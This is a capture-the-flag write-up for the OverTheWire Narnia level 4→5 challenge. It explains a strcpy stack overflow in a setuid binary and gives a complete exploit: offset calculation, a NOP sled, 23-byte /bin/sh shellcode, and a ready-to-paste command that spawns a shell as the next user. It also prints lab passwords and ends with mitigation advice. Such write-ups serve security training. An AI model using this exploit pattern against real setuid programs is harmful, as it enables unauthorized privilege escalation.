---
title: "OverTheWire Narnia — Level 4 → 5"
description: "A step by step tutorial for OverTheWire Narnia Level 4 → 5."
pubDate: "2024-06-17"
slug: "overTheWire-Narnia-Level-4-to-5"
category: "Pwn"
series: "narnia"
seriesOrder: 5
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "buffer-overflow", "shellcode", "gdb", "suid", "ssh"]
officialUrl: "https://overthewire.org/wargames/narnia/narnia5.html"
comments: true
readingTime: 5
---

## Login

Use the password from Level 3→4 (in my run it was `thaenohtai`):

```bash
ssh narnia4@narnia.labs.overthewire.org -p 2226
# password: thaenohtai
```

---

## Task

We have a binary **`/narnia/narnia4`**. Running it shows nothing:

```bash
cd /narnia
./narnia4
# (no output, just exits)
```

So we’ll check the source.

---

## Source Code

```c
#include <string.h>
#include <stdlib.h>
#include <stdio.h>
#include <ctype.h>

extern char **environ;

int main(int argc, char **argv){
    int i;
    char buffer[256];

    for(i = 0; environ[i] != NULL; i++)
        memset(environ[i], '\0', strlen(environ[i]));

    if(argc > 1)
        strcpy(buffer,argv[1]);

    return 0;
}
```

### Analysis

* A **256-byte local stack buffer** (`buffer[256]`).
* `strcpy(buffer, argv[1]);` performs an **unbounded copy** with no length check against `sizeof(buffer)`.
* Supplying more than 256 bytes overwrites saved frame metadata (`EBP`) and the saved return address (`RET`).
* The `for` loop walks `environ[i]` and fills every environment string with NUL bytes (`'\0'`) via `memset`, specifically neutralizing the classic `EGG=...` environment-variable shellcode technique.
* Because `argv` is untouched by that loop, we must place our **NOP sled and shellcode directly inside `argv[1]`** (landing inside `buffer` on the stack).

---

## Stack mechanics & why wiping `environ` fails

At process startup, the Linux kernel's `execve(2)` loader pushes `argc`, the `argv[]` and `environ[]` pointer arrays, the ELF auxiliary vector (`auxv`), and the raw NUL-terminated argument and environment strings near the top of the user stack before entering `_start` and `main`.

Even though `main()` calls `memset(environ[i], '\0', strlen(environ[i]))`, that only zeroes the character bytes *in place*—it does not shrink or reclaim the stack space those environment strings originally occupied. Any difference in your shell's environment variables (`LINES`, `COLUMNS`, `PWD`, etc.) before `execve` still shifts `main`'s initial `ESP` downward by tens or hundreds of bytes. That is why `setarch i386 -R env -i` remains mandatory here: `env -i` starts with an empty environment *before* `execve` lays out the stack, and `setarch i386 -R` sets `ADDR_NO_RANDOMIZE` to disable ASLR outside GDB.

Inside `main`, the verified offset to `RET` is `260` bytes (`256 + 4` for saved `EBP`):

```text
Low addresses                                       High addresses
+---------------------+---------------+---------------+------------+
| buffer[0 .. 255]    | saved EBP (4) | saved RET (4) | argv / env |
+---------------------+---------------+---------------+------------+
  ------ strcpy(buffer, argv[1]) writes low -> high -------------->
```

Notice that `int i;` does not sit between `buffer` and `saved EBP`—GCC either keeps `i` in a CPU register or allocates scalar locals *below* character arrays at lower stack addresses. Always confirm the exact `RET` offset empirically in GDB rather than guessing from C declaration order.

### Companion inspection before GDB

Run `objdump -d -M intel /narnia/narnia4` to verify `main`'s stack frame size (`sub esp, ...`) and locate the exact instruction address right after `call strcpy@plt` for your breakpoint (rather than hardcoding `*main+121` across different builds). You can also check `readelf -l /narnia/narnia4 | grep GNU_STACK` (or `checksec --file=/narnia/narnia4`) to confirm `RWE` stack permissions and verify that `__stack_chk_fail` is absent.

* **Offset to `RET`**: `256` (`buffer`) + `4` (`saved EBP`) = **260 bytes**.
* Payload: `236×NOP` + **23-byte `/bin/sh` shellcode** + `1×NOP` = **260 bytes**, followed by `RET`.
* `RET` must point **inside the sled** and contain **no `\x00` bytes** (`bash` strips NULs from `$(...)`, and `strcpy` stops at `\x00`).
* Use `setarch i386 -R env -i` with the exact `/narnia/narnia4` path so `argv[0]` length, empty `environ`, and disabled ASLR match between GDB and the real run.

**Shellcode**: standard 23-byte `/bin/sh`:

```python
b"\x31\xc0\x50\x68\x2f\x2f\x73\x68"
b"\x68\x2f\x62\x69\x6e"
b"\x89\xe3\x89\xc1\x89\xc2"
b"\xb0\x0b\xcd\x80"
```

---

## Solution

### 1) Confirm offset

```bash
gdb /narnia/narnia4
(gdb) run $(python3 -c 'print("A"*260 + "BBBB")')
```

EIP shows `0x42424242` → confirmed RET offset.

---

### 2) Find return address

Set a breakpoint after `strcpy`:

```gdb
(gdb) break *main+121
(gdb) run $(python3 -c 'print("A"*260)')
(gdb) x/200x $esp-400
```

You’ll see a **big NOP sled** in memory (`0x90` bytes) when you run the sled-sized payload or inspect the buffer region. Choose an address comfortably inside the `0x90` block (with no `00` byte), e.g. `0xffffd7b4`. Note that inside GDB, `whoami` will remain `narnia4` because the kernel drops `setuid` privileges under `ptrace`; privilege escalation to `narnia5` happens only when you execute `/narnia/narnia4` directly in Step 3.

---

### 3) Exploit with sled + shellcode

```bash
setarch i386 -R env -i /narnia/narnia4 "$(python3 - <<'PY'
import sys,struct
SLED  = b"\x90"*236
SHELL = (b"\x31\xc0\x50\x68\x2f\x2f\x73\x68"
         b"\x68\x2f\x62\x69\x6e"
         b"\x89\xe3\x89\xc1\x89\xc2"
         b"\xb0\x0b\xcd\x80")
PAD   = b"\x90"*(260 - len(SLED) - len(SHELL))
RET   = 0xffffd7b4   # pick from your GDB dump
sys.stdout.buffer.write(SLED+SHELL+PAD+struct.pack("<I",RET))
PY
)"
```

---

### 4) Verify

```bash
whoami
# narnia5
cat /etc/narnia_pass/narnia5
```

---

## Password

From my run:

```
faimahchiy
```

Yours may differ depending on snapshot.

---

## Troubleshooting

* **Segfault immediately** → RET wrong. Redo `x/200x $esp-400` and pick another address inside the NOP block.
* **Illegal instruction** → your sled too small; expand to 200+ NOPs.
* **Still as narnia4** → confirm binary is SUID narnia5:

```bash
ls -l /narnia/narnia4
# -r-sr-x--- 1 narnia5 narnia4 ...
```

* **Payload truncated** → Always use `sys.stdout.buffer.write(...)` in Python 3 (never `print`, which UTF-8-encodes `\x90` as `0xc2 0x90`). Also verify that you invoke `/narnia/narnia4` with the exact same path string in both GDB and the direct exploit so `argv[0]` length stays identical.

---

## Why clearing `environ` isn't a real fix

Zeroing `environ` is a textbook **point mitigation**: it blocks shellcode stored in environment variables while leaving the underlying memory-corruption bug (`strcpy` into a fixed-size stack buffer) wide open via `argv[1]`. Even if stack execution were blocked, an attacker who controls `RET` could still redirect execution into existing library code (`ret2libc` or ROP) whenever ASLR and canaries are missing.

Modern Linux toolchains eliminate this whole vulnerability class through defense-in-depth:

* **Bounded string operations:** Check `strlen(argv[1]) < sizeof(buffer)` upfront or use `snprintf` / `strlcpy` so untrusted arguments cannot overflow the 256-byte frame slot.
* **Stack canaries (`-fstack-protector-strong`):** Inserts a runtime guard word before saved `EBP`/`RET` and aborts via `__stack_chk_fail` before `main` returns if the buffer overflows.
* **Hardware `NX` + `ASLR` + `PIE`:** Non-executable stack pages (`PT_GNU_STACK` without `X`) stop injected shellcode from running, while ASLR and PIE randomize stack and code addresses across runs.
* **`-D_FORTIFY_SOURCE=2/3`:** Because `sizeof(buffer)` is known at compile time, fortified `glibc` headers replace `strcpy` with `__strcpy_chk`, trapping the 257th byte at copy time.

---

## Copy-paste quick run

```bash
setarch i386 -R env -i /narnia/narnia4 "$(python3 - <<'PY'
import sys,struct
SLED  = b"\x90"*236
SHELL = (b"\x31\xc0\x50\x68\x2f\x2f\x73\x68"
         b"\x68\x2f\x62\x69\x6e"
         b"\x89\xe3\x89\xc1\x89\xc2"
         b"\xb0\x0b\xcd\x80")
PAD   = b"\x90"*(260 - len(SLED) - len(SHELL))
RET   = 0xffffd7b4
sys.stdout.buffer.write(SLED+SHELL+PAD+struct.pack("<I",RET))
PY
)"
whoami
cat /etc/narnia_pass/narnia5
```

---

**Congrats 🎉** You exploited another classic **stack buffer overflow** with argv injection. Onward to **Level 5 → 6**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

